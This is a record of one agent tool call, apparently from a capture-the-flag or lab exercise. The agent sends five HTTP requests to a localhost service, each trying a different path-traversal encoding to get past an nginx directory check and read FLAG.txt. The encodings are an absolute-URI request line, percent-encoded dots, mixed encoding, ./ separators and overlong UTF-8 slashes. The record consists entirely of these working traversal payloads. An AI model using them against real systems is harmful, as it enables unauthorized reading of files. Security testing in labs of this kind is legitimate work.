# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"abs_form","params":{"packet":"GET http://127.0.0.1:32995/api/s3/..%2f..%2f..%2fFLAG.txt HTTP/1.1\r\nHost: 127.0.0.1:32995\r\nUser-Agent: Mozilla/5.0\r\n\r\n","timeout":10},"reason":"绝对 URI 形式绕过 nginx 目录检查","tool_name":"do_http_request"},{"identifier":"enc_dots","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/%2e%2e%2f%2e%2e%2f%2e%2e%2fFLAG.txt"},"reason":"编码 dot 三段穿越","tool_name":"do_http_request"},{"identifier":"mixed_enc","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f.%2e%2f.%2e%2fFLAG.txt"},"reason":"混合编码 dot 穿越","tool_name":"do_http_request"},{"identifier":"dot_slash_dot","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f.%2f..%2f.%2f..%2fFLAG.txt"},"reason":"用 ./ 分隔三段回退","tool_name":"do_http_request"},{"identifier":"overlong","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%c0%af..%c0%af..%c0%afFLAG.txt"},"reason":"overlong UTF-8 斜杠穿越","tool_name":"do_http_request"}],"identifier":"ngx_bypass_3up"}
```

